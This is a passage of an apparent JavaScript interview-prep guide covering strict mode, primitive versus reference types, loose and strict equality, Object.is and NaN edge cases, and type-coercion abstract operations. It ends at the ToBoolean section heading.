"use strict";
function f(a) {
  a = 20;
  console.log(a, arguments[0]);
}
f(10); // 20 10
```

✅ In non-strict mode → both would reflect 20 (linked).
✅ In strict mode → they are **independent**.

---

## **8️⃣ Prevents Reserved Keywords**

Following words are reserved for **future use** under strict mode:

```
implements, interface, let, package,
private, protected, public, static, yield
```

Using them as variable names throws a **SyntaxError**.

```js
"use strict";
let package = 1; // ❌ SyntaxError
```

---

## **9️⃣ Function Declaration Inside Blocks**

Before ES6, function declarations inside blocks were ambiguous.
Strict mode makes them **block-scoped**, not hoisted globally.

```js
"use strict";
if (true) {
  function sayHi() { console.log("Hi"); }
}
sayHi(); // ❌ ReferenceError
```

✅ Only available inside the block.

---

## **🔟 Silent Failures Become Errors**

| Operation                      | Non-strict    | Strict        |
| ------------------------------ | ------------- | ------------- |
| Assign to read-only property   | Ignored       | ❌ TypeError   |
| Assign to getter-only property | Ignored       | ❌ TypeError   |
| Delete undeletable property    | Returns false | ❌ TypeError   |
| Duplicate params               | Allowed       | ❌ SyntaxError |

---

## **11️⃣ In Classes and Modules**

* **Classes** and **ES Modules** are **automatically in strict mode**.
* You don’t need `"use strict"` explicitly.

```js
export function hello() { // strict by default
  // ...
}
class User {} // also strict
```

✅ So modern JS code (modules + classes) always runs in strict mode.

---

## **12️⃣ Strict Mode in Arrow Functions**

Arrows don’t bind their own `this`, but strict mode still affects them.

```js
"use strict";
const fn = () => console.log(this);
fn(); // undefined (same as global strict behavior)
```

✅ Arrow inherits outer `this`,
and if outer scope is strict → `this` stays `undefined`.

---

## **13️⃣ Strict Mode in Constructors**

Strict mode prevents accidental global assignment inside constructors.

```js
"use strict";
function Person(name) {
  this.name = name;
}
new Person("Arjun"); // ✅ works
Person("Arjun");     // ❌ TypeError (this = undefined)
```

✅ In non-strict mode → would have created global `name`.

---

## **14️⃣ Prevents Implicit Globals (Common Bug)**

Without strict mode:

```js
function test() {
  undeclared = 42; // creates global var
}
test();
console.log(globalThis.undeclared); // 42
```

With strict mode:

```js
"use strict";
function test() {
  undeclared = 42; // ❌ ReferenceError
}
```

✅ Prevents unintentional pollution of global scope.

---

## **15️⃣ JSON Compatibility**

Strict mode syntax matches JSON rules:

* No octal literals (`010`)
* No trailing commas
* Safer numeric parsing

So it makes your code more portable and standard.

---

## **16️⃣ Best Practices**

| Rule                                          | Reason                            |
| --------------------------------------------- | --------------------------------- |
| Always use `"use strict"` in non-module files | Makes errors explicit             |
| Avoid global strict unless modular            | Keeps third-party code unaffected |
| Always declare variables                      | Avoid ReferenceErrors             |
| Never rely on implicit `this`                 | Bind explicitly or use arrow      |
| Avoid `arguments` modification                | Breaks under strict mode          |

---

## **17️⃣ Real-World Debug Tip**

If you’re debugging legacy code:

```js
(function(){
  "use strict";
  // your modern code here
})();
```

✅ Keeps strict mode local without breaking legacy global scripts.

---

## **18️⃣ Interview-Level Summary**

> “Strict Mode enforces cleaner and more secure JavaScript.
> It disallows undeclared variables, duplicate parameters, `with` statements, and silent errors.
> It changes `this` to `undefined` in normal functions, isolates `eval`, and prevents unsafe assignments.
> Classes and modules are strict by default.
> It’s a must for modern, predictable JS execution.”

---

## **19️⃣ Quick Comparison Table**

| Feature                | Non-Strict    | Strict Mode   |
| ---------------------- | ------------- | ------------- |
| Implicit globals       | Allowed       | ❌ Error       |
| Duplicate params       | Allowed       | ❌ Error       |
| `this` (function call) | Global object | ❌ undefined   |
| Write to read-only     | Ignored       | ❌ Error       |
| Octal literals         | Allowed       | ❌ Error       |
| `with`                 | Allowed       | ❌ Error       |
| `eval` scope           | Leaks vars    | Isolated      |
| `arguments` sync       | Linked        | Independent   |
| Classes/modules        | Manual strict | Always strict |

---

## **20️⃣ Mnemonic for Memory**

```
S T R I C T
S – Stops silent errors
T – Throws on unsafe actions
R – Removes ambiguity (this, eval)
I – Isolates eval & arguments
C – Cleaner code
T – TDZ-friendly modern standard
```

---



---

# ** — Primitive vs Reference Types (Mutability)**

---

## **1️⃣ Two Broad Categories in JavaScript**

All data in JS falls into **two types of storage semantics**:

| Category            | Examples                                                               | Stored as      | Copied as        | Mutable?    |
| ------------------- | ---------------------------------------------------------------------- | -------------- | ---------------- | ----------- |
| **Primitive types** | `string`, `number`, `boolean`, `null`, `undefined`, `symbol`, `bigint` | Actual value   | **By value**     | ❌ Immutable |
| **Reference types** | `object`, `array`, `function`, `date`, `map`, `set`, `regexp`          | Heap reference | **By reference** | ✅ Mutable   |

---

## **2️⃣ Primitive Types — Stored by Value**

Each primitive value is **self-contained** — its identity is its value.
When you assign or pass it, a **copy of the value** is made.

Example:

```js
let a = 10;
let b = a; // copy of value
b++;
console.log(a); // 10
console.log(b); // 11
```

`a` and `b` are completely independent — stored separately in memory.

---

### **Immutability**

Primitives cannot be changed after creation.

Example:

```js
let s = 'Hello';
s[0] = 'Y';
console.log(s); // "Hello"
```

Strings are immutable — you can create a new one, but not modify the existing.

```js
s = s + ' World'; // new string created
```

---

### **Primitive Wrappers**

Although primitives are not objects, JS temporarily wraps them in **object wrappers** when you access properties.

```js
let str = 'abc';
console.log(str.toUpperCase()); // "ABC"
```

Internally:

* Engine boxes `str` into a temporary `String` object.
* Calls `String.prototype.toUpperCase()`.
* Immediately discards the wrapper.

Hence:

```js
typeof str; // "string"
typeof new String('abc'); // "object"
```

---

### **Special Case: `null`**

```js
typeof null; // "object"
```

That’s a **historic bug** from early JS — `null` is primitive but misclassified.

---

### **Special Case: `Symbol` and `BigInt`**

Both are **primitive and immutable**:

```js
const sym = Symbol('id');
const big = 123n;
```

---

## **3️⃣ Reference Types — Stored by Reference**

Objects, arrays, and functions are **stored in heap memory**.
The variable itself holds only a **reference (pointer)** to that location.

Example:

```js
let a = { x: 1 };
let b = a; // copy reference, not value
b.x = 2;
console.log(a.x); // 2
```

Both `a` and `b` point to the **same object** in heap memory.

---

### **Diagram**

```
Stack:
a ─────┐
b ─────┘  →  Heap: { x: 2 }
```

Any modification via one variable affects the same shared object.

---

## **4️⃣ Copy by Reference vs Copy by Value**

| Operation                        | Result                                   |
| -------------------------------- | ---------------------------------------- |
| Copying primitives (`let b = a`) | Creates a **separate copy**              |
| Copying objects (`let b = a`)    | Copies **the reference**                 |
| Comparing primitives (`===`)     | Compares **values**                      |
| Comparing objects (`===`)        | Compares **references (memory address)** |

Example:

```js
let a = [1, 2];
let b = [1, 2];
console.log(a === b); // false (different references)
```

---

## **5️⃣ Shallow vs Deep Copy**

When you clone objects, you decide how to handle nested references.

### **Shallow Copy**

Copies top-level properties only — nested objects still share references.

```js
const a = { x: 1, y: { z: 2 } };
const b = { ...a };
b.y.z = 9;
console.log(a.y.z); // 9 (same reference)
```

### **Deep Copy**

Recursively copies all nested data.

Options:

```js
const b = structuredClone(a);
// or
const b = JSON.parse(JSON.stringify(a));
```

---

## **6️⃣ Mutability**

| Type                          | Mutable?    | Example                                   |
| ----------------------------- | ----------- | ----------------------------------------- |
| `number`, `string`, etc.      | ❌ Immutable | You can’t change the value in-place       |
| `object`, `array`, `function` | ✅ Mutable   | You can add, remove, or modify properties |

Example:

```js
const obj = { name: 'Arjuna' };
obj.name = 'Rawat'; // allowed (mutating object)
```

However:

```js
const num = 5;
num++; // new value created
```

Numbers are immutable — every change results in a **new value**.

---

## **7️⃣ Pass by Value vs Pass by Reference (in functions)**

JS function arguments are **always passed by value** —
but if that value is a **reference**, the function receives a **copy of the reference** (still pointing to the same object).

Example:

```js
function mutate(o) {
  o.x = 100;
}
const a = { x: 1 };
mutate(a);
console.log(a.x); // 100
```

But reassigning inside the function doesn’t affect the original:

```js
function reassign(o) {
  o = { x: 200 }; // rebinds local o
}
reassign(a);
console.log(a.x); // 100
```

---

## **8️⃣ Practical Mutation Pitfalls**

### **a) Shared References**

```js
let a = [1, 2];
let b = a;
b.push(3);
console.log(a); // [1, 2, 3]
```

### **b) Cloning Fix**

```js
let a = [1, 2];
let b = [...a];
b.push(3);
console.log(a); // [1, 2]
```

---

## **9️⃣ Checking Types Correctly**

| Type      | Check                                    |
| --------- | ---------------------------------------- |
| Primitive | `typeof x === 'string' / 'number' / ...` |
| Array     | `Array.isArray(x)`                       |
| Object    | `x !== null && typeof x === 'object'`    |
| Function  | `typeof x === 'function'`                |

---

## **🔟 Comparing Values**

| Comparison     | Explanation                   |
| -------------- | ----------------------------- |
| `===` (strict) | Compares both type and value  |
| `==` (loose)   | Performs coercion (avoid)     |
| Objects        | Compare by reference identity |
| Primitives     | Compare by actual value       |

```js
const a = { n: 1 };
const b = { n: 1 };
console.log(a === b); // false

const x = 10;
const y = 10;
console.log(x === y); // true
```

---

## **11️⃣ Wrapper Object Behavior**

Each primitive type (except `null` and `undefined`) has an **object wrapper**:

| Primitive | Wrapper Object | Example                |
| --------- | -------------- | ---------------------- |
| `string`  | `String`       | `'a'.toUpperCase()`    |
| `number`  | `Number`       | `(123).toFixed(2)`     |
| `boolean` | `Boolean`      | `(true).toString()`    |
| `symbol`  | `Symbol`       | Created via `Symbol()` |
| `bigint`  | `BigInt`       | 123n                   |

These are **temporary objects** created automatically when calling methods on primitives.

---

## **12️⃣ Garbage Collection**

* **Primitives:** stored directly on stack; auto-collected when out of scope.
* **Objects:** stored on heap; GC removes them when no references remain.

Example:

```js
let obj = { a: 1 };
let ref = obj;
obj = null; // object still referenced by ref → not GCed yet
ref = null; // now eligible for GC
```

---

## **13️⃣ Copy and Equality Cheat Sheet**

| Operation         | Primitive       | Reference              |
| ----------------- | --------------- | ---------------------- |
| Assignment        | Value copy      | Reference copy         |
| Equality (`===`)  | Value compare   | Reference compare      |
| Mutation effect   | Independent     | Shared                 |
| Function argument | Passed by value | Reference value copied |
| Storage           | Stack           | Heap                   |

---

## **14️⃣ Rapid-Fire Q/A**

**Q:** Are primitives mutable?
**A:** No. You can’t modify them; any operation returns a new value.

**Q:** Are arrays primitive or reference types?
**A:** Reference — they are objects.

**Q:** What happens when you assign one object to another?
**A:** Both point to the same memory reference.

**Q:** If you do `let b = a; b.x = 1;` and `a` was an object — does `a.x` change?
**A:** Yes, both share the same reference.

**Q:** Is string mutable?
**A:** No — all string operations create a new string.

**Q:** Why is `typeof null === 'object'`?
**A:** Legacy bug — `null` is primitive, but early implementation used object tag 0.

**Q:** How to clone an object safely?
**A:** Use `{...obj}`, `Object.assign({}, obj)`, or `structuredClone()`.

**Q:** Are numbers passed by value or reference?
**A:** Value — they’re primitives.

**Q:** What’s the difference between deep and shallow copy?
**A:** Shallow copies only duplicate top-level fields; deep copies recursively copy nested objects.

---

## **15️⃣ Memory Visualization**

```
let a = 5;
let b = a;
b++;
// Stack
a → 5
b → 6
```

```
let a = { x: 1 };
let b = a;
b.x = 2;
// Stack
a → ref#1
b → ref#1
Heap
ref#1: { x: 2 }
```

---

## **16️⃣ Interview Summary**

> “Primitives are immutable and copied by value.
> Objects, arrays, and functions are reference types — variables hold a reference to the same heap object.
> Mutating via one reference affects all that share it.”

---



---

# **Equality: `==` vs `===` (Type Coercion)**

---

## **1️⃣ The Core Difference**

| Operator                     | Type Check | Coercion | Behavior                                            |
| ---------------------------- | ---------- | -------- | --------------------------------------------------- |
| **`===` (Strict equality)**  | ✅ Yes      | ❌ No     | Compares *type + value* exactly                     |
| **`==` (Abstract equality)** | ❌ No       | ✅ Yes    | Converts operands to same type first, then compares |

---

### **Strict Equality (`===`)**

* No type conversion.
* Values must be identical **in type and value**.
* Safe, predictable, and recommended.

Example:

```js
1 === '1';     // false
true === 1;    // false
undefined === null; // false
NaN === NaN;   // false
```

---

### **Loose Equality (`==`)**

* Converts both sides to a common type before comparing.
* Conversion rules can be **nasty and non-intuitive**.
* Designed in the early JS days for convenience, now considered error-prone.

Example:

```js
1 == '1';      // true
true == 1;     // true
false == 0;    // true
null == undefined; // true
'0' == false;  // true
```

---

## **2️⃣ Strict Equality Detailed Rules (`===`)**

`a === b` returns true **if and only if**:

1. Both have the **same type**, and
2. They are **the same value**.

### Special cases:

* `NaN === NaN` → `false`
  (Because NaN is *not equal to anything*, even itself)
* `+0 === -0` → `true`
  (They are treated as equal, even though distinct at bit level)
* Different object references → `false`, even if same content.

Example:

```js
{} === {}; // false
[] === []; // false
```

They are separate heap objects.

---

## **3️⃣ Loose Equality Detailed Rules (`==`)**

When operands differ in type, JS follows the **Abstract Equality Comparison Algorithm** (ECMAScript Spec §7.2.14).
Here’s how it *really* works.

---

### **Step-by-step Coercion Summary**

| Scenario               | Coercion Behavior                                           |
| ---------------------- | ----------------------------------------------------------- |
| **Same type**          | Compare as with `===`                                       |
| **null & undefined**   | Equal to each other only                                    |
| **Number ↔ String**    | String → Number, then compare                               |
| **Boolean ↔ anything** | Boolean → Number (true→1, false→0)                          |
| **Object ↔ primitive** | Object → primitive using `ToPrimitive` (valueOf → toString) |

---

### **Key Conversion Patterns**

| Expression          | Conversion Result  | Final Compare  | Result |
| ------------------- | ------------------ | -------------- | ------ |
| `'1' == 1`          | `'1' → 1`          | 1 == 1         | true   |
| `true == 1`         | `true → 1`         | 1 == 1         | true   |
| `false == 0`        | `false → 0`        | 0 == 0         | true   |
| `null == undefined` | special case       | —              | true   |
| `'0' == false`      | `'0'→0`, `false→0` | 0 == 0         | true   |
| `'' == 0`           | `''→0`             | 0 == 0         | true   |
| `[] == ''`          | `[]→''`            | `'' == ''`     | true   |
| `[] == 0`           | `[]→''`, `''→0`    | 0 == 0         | true   |
| `[1] == 1`          | `[1]→'1'→1`        | 1 == 1         | true   |
| `[1,2] == '1,2'`    | `[1,2]→'1,2'`      | `'1,2'=='1,2'` | true   |

---

### **Null and Undefined Special Rule**

`null == undefined` → **true**
All other comparisons with `null` or `undefined` → **false**

```js
null == 0;       // false
undefined == 0;  // false
```

---

## **4️⃣ Object to Primitive Conversion**

When comparing an object with a primitive, JS tries:

1. `obj.valueOf()` — if returns a primitive, use it
2. Else, `obj.toString()`

Example:

```js
const a = [1];
a.valueOf(); // [1] (not primitive)
a.toString(); // '1'
a == 1; // true
```

---

## **5️⃣ The NaN Trap**

`NaN` is never equal to anything, not even itself:

```js
NaN === NaN; // false
NaN == NaN;  // false
```

Use:

```js
Number.isNaN(NaN); // true
Object.is(NaN, NaN); // true
```

---

## **6️⃣ Weirdest WTF Coercions**

| Expression         | Reason                                                                | Result   |         |
| ------------------ | --------------------------------------------------------------------- | -------- | ------- |
| `[] == ![]`        | `![] → false` → `[] == false` → `[]→''`, `false→0` → `''==0` → `0==0` | ✅ true   |         |
| `[] == ''`         | `[]→''`                                                               | `''==''` | ✅ true  |
| `[] == 0`          | `[]→''` → `''→0`                                                      | `0==0`   | ✅ true  |
| `'' == 0`          | `''→0`                                                                | `0==0`   | ✅ true  |
| `[null] == ''`     | `[null]→''`                                                           | `''==''` | ✅ true  |
| `[undefined] == 0` | `[undefined]→''→0`                                                    | `0==0`   | ✅ true  |
| `false == 'false'` | `'false'→NaN`, `false→0`                                              | `0==NaN` | ❌ false |
| `null == 0`        | special case, no coercion                                             | ❌ false  |         |

---

## **7️⃣ Safer Comparisons**

| Use               | Instead of                            |
| ----------------- | ------------------------------------- |
| `===`             | `==`                                  |
| `!==`             | `!=`                                  |
| `Object.is(a, b)` | for edge cases like `NaN` and `+0/-0` |

Example:

```js
Object.is(NaN, NaN); // true
Object.is(+0, -0); // false
```

---

## **8️⃣ Strict Inequality**

| Operator | Behavior          |
| -------- | ----------------- |
| `!==`    | Opposite of `===` |
| `!=`     | Opposite of `==`  |

Example:

```js
1 != '1';   // false
1 !== '1';  // true
```

---

## **9️⃣ The Boolean Conversion Behind ==**

When coercion happens:

* `false → 0`
* `true → 1`
* `'' → 0`
* `[] → 0`
* `[anything] → NaN` if can’t convert cleanly
* `{}` → `[object Object]` (string)

Example:

```js
if ('0') console.log('truthy'); // truthy
```

But `'0' == false` is true due to coercion:

```js
'0' == false // true
```

---

## **🔟 Quick Rule Summary**

1. `===` compares **type + value**, no coercion.
2. `==` performs **type coercion** via specific rules.
3. `null` only equals `undefined`.
4. `NaN` never equals anything.
5. Objects compare by **reference**, not content.
6. Always prefer `===` unless coercion is intentional.

---

## **11️⃣ Interview Quick Answers**

**Q:** What’s the difference between `==` and `===`?
**A:** `===` is strict (no coercion). `==` coerces types before comparing.

**Q:** Why is `NaN === NaN` false?
**A:** Because NaN is defined as “not equal to anything,” even itself.

**Q:** Is `0 == '0'` true?
**A:** Yes — string `'0'` coerces to number `0`.

**Q:** What about `[] == ''`?
**A:** True — `[]` → `''` → both empty strings.

**Q:** `[] == ![]` true or false?
**A:** `true`. Because `![]` → `false`, then both sides coerce to `0`.

**Q:** How to safely check NaN?
**A:** `Number.isNaN(x)` or `Object.is(x, NaN)`.

**Q:** Why does `null == undefined` return true?
**A:** It’s a special rule in the spec: they are considered loosely equal to each other only.

**Q:** Is `'0' == false` true?
**A:** Yes — `'0'→0` and `false→0`, so both are equal.

---

## **12️⃣ Recommended Practice**

✅ Always use:

* `===` and `!==`
* `Number.isNaN()` instead of `== NaN`
* `Object.is()` for `NaN` and `+0/-0` precision
* Avoid implicit coercion in equality checks.

---

## **13️⃣ Comparison Summary Table**

| Expression            | Result | Why                |
| --------------------- | ------ | ------------------ |
| `'1' == 1`            | true   | String → number    |
| `1 === 1`             | true   | Same type/value    |
| `true == 1`           | true   | true → 1           |
| `false == 0`          | true   | false → 0          |
| `'' == 0`             | true   | '' → 0             |
| `'0' == false`        | true   | '0'→0, false→0     |
| `null == undefined`   | true   | Special rule       |
| `null === undefined`  | false  | Different types    |
| `NaN == NaN`          | false  | NaN ≠ anything     |
| `Object.is(NaN, NaN)` | true   | Spec-level correct |
| `[] == ![]`           | true   | Both → 0           |
| `[1] == 1`            | true   | [1]→'1'→1          |

---

## **14️⃣ Mnemonic Rule**

> **“=== compares without conversion; == compares after confusion.”**

---

## **15️⃣ Interview Summary (One-Liner)**

> “`===` checks both type and value with no coercion.
> `==` coerces operands before comparison, which can cause unexpected results.
> Always prefer `===` unless you explicitly need type conversion.”

---

# **JavaScript: Strict Equality Edge Cases (`===`, `NaN`, `Object.is`)**

---

## **1. Core Concept — Equality in JavaScript**

Equality in JS comes in **three flavors**, and understanding them precisely is critical for avoiding silent bugs.

| Operator      | Name                | Type Conversion                                | Common Use              |
| ------------- | ------------------- | ---------------------------------------------- | ----------------------- |
| `==`          | Loose equality      | ✅ Performs coercion                            | Avoid it in modern code |
| `===`         | Strict equality     | ❌ No coercion                                  | Reliable comparison     |
| `Object.is()` | Same-value equality | ❌ No coercion + handles `NaN` & `-0` correctly | Edge-case safe          |

---

## **2. Strict Equality (`===`)**

### **Definition**

`a === b`
returns `true` **only if**:

1. Both have **the same type**
2. Both have **the same value**

### **Rule**

No type conversion happens.

```js
5 === 5        // true
5 === '5'      // false
true === 1     // false
null === undefined // false
```

---

## **3. Internal Algorithm — How `===` Works**

For `a === b`:

1. If `typeof a !== typeof b` → return **false**
2. If both are primitives → compare values directly
3. If both are objects → compare **references**
4. Special handling for `NaN` and `-0`:

   * `NaN === NaN` → **false**
   * `+0 === -0` → **true**

---

## **4. The NaN Trap**

### **NaN is never equal to anything, not even itself**

```js
NaN === NaN; // false
NaN == NaN;  // false
```

Why?
`NaN` (Not a Number) means "invalid numeric value."
Since it doesn’t represent a real number, comparing it to anything (including itself) returns false.

---

### **Correct way to check NaN**

```js
Number.isNaN(NaN);     // true ✅
Number.isNaN('foo');   // false ✅
isNaN('foo');          // true ❌ (old global version coerces)
```

**Key difference:**

* `isNaN()` coerces input to number before checking.
* `Number.isNaN()` checks without coercion (strict).

---

## **5. +0 vs -0 Edge Case**

JavaScript has two zeros:

* `+0`
* `-0`

They behave almost identically… except in comparisons and math.

```js
+0 === -0;       // true ❌ (looks same)
1 / +0;          // Infinity
1 / -0;          // -Infinity ✅
```

So while strict equality considers them equal, mathematically they’re **not identical**.

---

## **6. `Object.is()` — The True Equality Checker**

### **Definition**

`Object.is(a, b)` checks if two values are **the same value** (per ES6 “SameValue” algorithm).

It’s like `===` but with **two key differences**:

1. `Object.is(NaN, NaN)` → `true`
2. `Object.is(+0, -0)` → `false`

---

### **Comparison Table**

| Comparison                | `===`   | `Object.is()` | Explanation                          |
| ------------------------- | ------- | ------------- | ------------------------------------ |
| `5 === 5`                 | ✅ true  | ✅ true        | Same number                          |
| `'a' === 'a'`             | ✅ true  | ✅ true        | Same string                          |
| `NaN === NaN`             | ❌ false | ✅ true        | `Object.is` recognizes NaN sameness  |
| `+0 === -0`               | ✅ true  | ❌ false       | `Object.is` distinguishes zero signs |
| `{}` === `{}`             | ❌ false | ❌ false       | Different object references          |
| `[] === []`               | ❌ false | ❌ false       | New array each time                  |
| `null === null`           | ✅ true  | ✅ true        | Both null                            |
| `undefined === undefined` | ✅ true  | ✅ true        | Both undefined                       |

---

### **Example**

```js
Object.is(NaN, NaN);    // true
Object.is(+0, -0);      // false
Object.is(42, 42);      // true
Object.is('x', 'x');    // true
```

---

## **7. When to Use `Object.is()`**

### **Use it when:**

* You need **accurate equality**, even for special numeric values.
* You’re comparing **floating-point results** (which may yield `NaN`).
* You’re implementing **state change detection** (e.g., React `Object.is` in hooks).

### **Example:**

```js
// React’s useState uses Object.is internally
const prev = NaN;
const next = NaN;
Object.is(prev, next); // true ✅ (state won’t update unnecessarily)
```

---

## **8. Objects & Reference Comparison**

### **Objects compare by reference, not structure**

```js
const a = { x: 1 };
const b = { x: 1 };

a === b; // false
Object.is(a, b); // false
```

Both `===` and `Object.is()` return false — different references.

But:

```js
const c = a;
a === c; // true
Object.is(a, c); // true
```

Same memory reference = same value.

---

## **9. Equality Summary Table**

| Type                  | Example             | `==`    | `===`   | `Object.is()` | Notes                              |
| --------------------- | ------------------- | ------- | ------- | ------------- | ---------------------------------- |
| Number vs String      | `5` vs `'5'`        | ✅ true  | ❌ false | ❌ false       | `==` coerces types                 |
| `null` vs `undefined` | `null == undefined` | ✅ true  | ❌ false | ❌ false       | Only equal under `==`              |
| `NaN`                 | `NaN == NaN`        | ❌ false | ❌ false | ✅ true        | Only `Object.is` detects correctly |
| `+0` vs `-0`          | `+0 == -0`          | ✅ true  | ✅ true  | ❌ false       | Only `Object.is` distinguishes     |
| Objects               | `{}` vs `{}`        | ❌ false | ❌ false | ❌ false       | Reference check only               |
| Same object ref       | `a` vs `a`          | ✅ true  | ✅ true  | ✅ true        | Same memory reference              |

---

## **10. Under the Hood (ECMAScript Algorithms)**

### **Strict Equality Comparison (ECMA §7.2.15)**

1. If types differ → false
2. If both are `undefined` or `null` → true
3. If both are numbers:

   * `NaN` → false
   * `+0` and `-0` → true
   * Otherwise, compare numerically
4. If both are strings → same sequence of code units
5. If both are booleans → same value
6. If both are objects → same reference
7. Otherwise → false

---

### **SameValue Comparison (Used by `Object.is`)**

1. Same type check
2. For numbers:

   * `NaN` equals `NaN`
   * `+0` not equal to `-0`
3. All other types: same as strict equality

---

## **11. Real-World Example: Floating-Point Comparison**

Floating-point arithmetic causes rounding errors.

```js
0.1 + 0.2 === 0.3; // false ❌
Object.is(0.1 + 0.2, 0.3); // false ❌
```

Instead:

```js
Math.abs((0.1 + 0.2) - 0.3) < Number.EPSILON; // true ✅
```

---

## **12. Common Gotchas**

| Case                | Problem | Explanation                   |
| ------------------- | ------- | ----------------------------- |
| `NaN === NaN`       | false   | NaN not equal to itself       |
| `0 === -0`          | true    | Signs ignored                 |
| `{}` === `{}`       | false   | Reference comparison          |
| `[] == false`       | true    | Coerced to `""` → 0 → false   |
| `null == undefined` | true    | Loose equality exception      |
| `Object.is(+0, -0)` | false   | Detects distinct signed zeros |

---

## **13. Rapid Fire Interview Questions**

### **Basics**

1. What’s the difference between `==` and `===`?
2. Why does `NaN === NaN` return false?
3. How can you reliably check for NaN?
4. Is `0 === -0` true or false?
5. What does `Object.is(+0, -0)` return?

---

### **Intermediate**

6. How does `Object.is()` differ from `===`?
7. Why might `Object.is()` be used in React’s state hooks?
8. What is the SameValue algorithm?
9. How are objects compared with `===`?
10. When does JS use “SameValueZero” comparison internally?

---

### **Advanced**

11. What’s the difference between SameValue and SameValueZero?
12. How does JS treat signed zeros in arithmetic vs equality?
13. Why doesn’t `Object.is` perform type coercion?
14. Which equality check does `Set` and `Map` use?
15. Why is `Number.isNaN()` preferred over `isNaN()`?

---

## **14. SameValueZero — Used Internally**

Used in `Set`, `Map`, and array methods like `includes()`.

### **Difference**

* `SameValueZero` treats `+0` and `-0` as equal (like `===`)
* But considers `NaN` equal to `NaN` (like `Object.is`)

**Examples:**

```js
[NaN].includes(NaN); // true ✅ (SameValueZero)
new Set([+0, -0]).size; // 1 ✅
```

---

## **15. Comparison Summary**

| Concept        | `==`      | `===`            | `Object.is()`         | `SameValueZero`            |
| -------------- | --------- | ---------------- | --------------------- | -------------------------- |
| Type coercion  | ✅ Yes     | ❌ No             | ❌ No                  | ❌ No                       |
| `NaN` equality | ❌ No      | ❌ No             | ✅ Yes                 | ✅ Yes                      |
| `+0` vs `-0`   | ✅ Equal   | ✅ Equal          | ❌ Different           | ✅ Equal                    |
| Used in        | Legacy JS | Code comparisons | React, equality utils | `Set`, `Map`, `includes()` |

---

## **16. Visualization**

```
                +----------------+
                |  == (Loose)    |
                |  Type coercion |
                +----------------+
                         ↓
                +----------------+
                |  === (Strict)  |
                |  No coercion   |
                |  NaN ≠ NaN     |
                |  +0 = -0       |
                +----------------+
                         ↓
                +----------------+
                | Object.is()    |
                |  True equality |
                |  NaN = NaN ✅   |
                |  +0 ≠ -0 ❌     |
                +----------------+
```

---

## **17. Final Recap**

| Rule                                | Result                      | Notes                      |
| ----------------------------------- | --------------------------- | -------------------------- |
| `===` → compares type + value       | Reliable for most use cases | Fails on `NaN`, `+0/-0`    |
| `Object.is()` → SameValue           | Handles all edge cases      | Slightly slower            |
| `Number.isNaN()` → check for NaN    | Avoids coercion pitfalls    | Use for numeric validation |
| `SameValueZero` → internal equality | Used in collections         | `+0` = `-0`, `NaN` = `NaN` |

---

## **18. Key Takeaway**

* Use `===` for **most comparisons**
* Use `Object.is()` for **precision and correctness**
* Use `Number.isNaN()` to check for **NaN**
* Remember: `NaN` is **never equal to itself**, and `+0` is **equal to -0** except in `Object.is()`

---
# 🧮 **Type Coercion Rules in JavaScript — The Full Abstract Operations Deep-Dive**

JavaScript’s **Type Coercion** is one of its most misunderstood yet most fundamental behaviors.
Every comparison, arithmetic, concatenation, or equality operation uses **hidden abstract operations** from the ECMAScript spec.

Let’s go full-core:
👉 how the JS engine converts values,
👉 internal algorithm rules (`ToPrimitive`, `ToNumber`, `ToString`, `ToBoolean`),
👉 all coercion tables,
👉 and every interview-level trap with exact reasoning.

---

## 🧠 1. What Is Type Coercion?

**Type Coercion** = automatic or implicit conversion of a value from one type to another.

There are **two forms:**

| Type                    | Description                      | Example        |
| ----------------------- | -------------------------------- | -------------- |
| **Explicit (Casting)**  | You manually convert             | `Number("10")` |
| **Implicit (Coercion)** | Engine converts during operation | `"5" * 2 → 10` |

---

## ⚙️ 2. JavaScript Type System Overview

JS has **7 primitive types**:

```
Number, String, Boolean, BigInt, Symbol, Undefined, Null
```

…and **Objects** (arrays, functions, etc.) that can be coerced *to primitives* via special internal logic.

---

## 🧩 3. Abstract Operations — Internal Conversion Functions

All coercion rules boil down to these four **abstract operations** (defined in ECMAScript spec):

| Operation                             | Purpose                     |
| ------------------------------------- | --------------------------- |
| `ToPrimitive(input, [preferredType])` | Converts object → primitive |
| `ToNumber(value)`                     | Converts anything → number  |
| `ToString(value)`                     | Converts anything → string  |
| `ToBoolean(value)`                    | Converts anything → boolean |

Let’s go through each in order — deeply.

---

# 🔹 4. `ToPrimitive(input, [preferredType])`

When a **non-primitive (object)** is used in a context that needs a primitive, JS tries to **unwrap** it.

The process:

1. If `input` is already primitive → return it.
2. Otherwise:

   * If object has `@@toPrimitive` method (`Symbol.toPrimitive`), call it.
   * Else, call `.valueOf()` — if it returns a primitive, use that.
   * Else, call `.toString()`.
   * If neither returns primitive → `TypeError`.

---

### Example 1 — Normal Object

```js
const obj = { valueOf() { return 10 } }
console.log(obj + 5) // 15
```

### Example 2 — Symbol.toPrimitive

```js
const user = {
  [Symbol.toPrimitive](hint) {
    return hint === "string" ? "User" : 100
  }
}
console.log(`${user}`)  // "User"
console.log(+user)      // 100
```

### Example 3 — Default hint

* For numeric context → hint = "number"
* For string concatenation → hint = "string"
* For `==` → hint = "default" (usually treated as "number")

---

## 🧱 5. `ToNumber(value)` — String → Number Conversion Rules

| Input       | Result                       | Notes                 |
| ----------- | ---------------------------- | --------------------- |
| `undefined` | `NaN`                        |                       |
| `null`      | `0`                          |                       |
| `true`      | `1`                          |                       |
| `false`     | `0`                          |                       |
| `""`        | `0`                          | Empty string          |
| `"123"`     | `123`                        | Normal numeric string |
| `"  10  "`  | `10`                         | Trimmed               |
| `"0xFF"`    | `255`                        | Hex                   |
| `"0b11"`    | `3`                          | Binary                |
| `"0o10"`    | `8`                          | Octal                 |
| `"abc"`     | `NaN`                        | Invalid               |
| `Symbol()`  | ❌ TypeError                  | Cannot convert        |
| Object      | → `ToPrimitive` then convert |                       |

### Examples:

```js
Number("42")        // 42
Number("")          // 0
Number("foo")       // NaN
Number(true)        // 1
Number(null)        // 0
Number(undefined)   // NaN
```

---

## ⚙️ 6. `ToString(value)` — Number → String Conversion Rules

| Input       | Result                         |
| ----------- | ------------------------------ |
| `null`      | `"null"`                       |
| `undefined` | `"undefined"`                  |
| `true`      | `"true"`                       |
| `false`     | `"false"`                      |
| `123`       | `"123"`                        |
| `NaN`       | `"NaN"`                        |
| `Infinity`  | `"Infinity"`                   |
| `Symbol()`  | ❌ TypeError                    |
| Object      | → `ToPrimitive` then to string |

Example:

```js
String([1,2,3]) // "1,2,3"
String({})      // "[object Object]"
```

---

## 🧩 7. `ToBoolean(value)` — Truthy / Falsy Rules

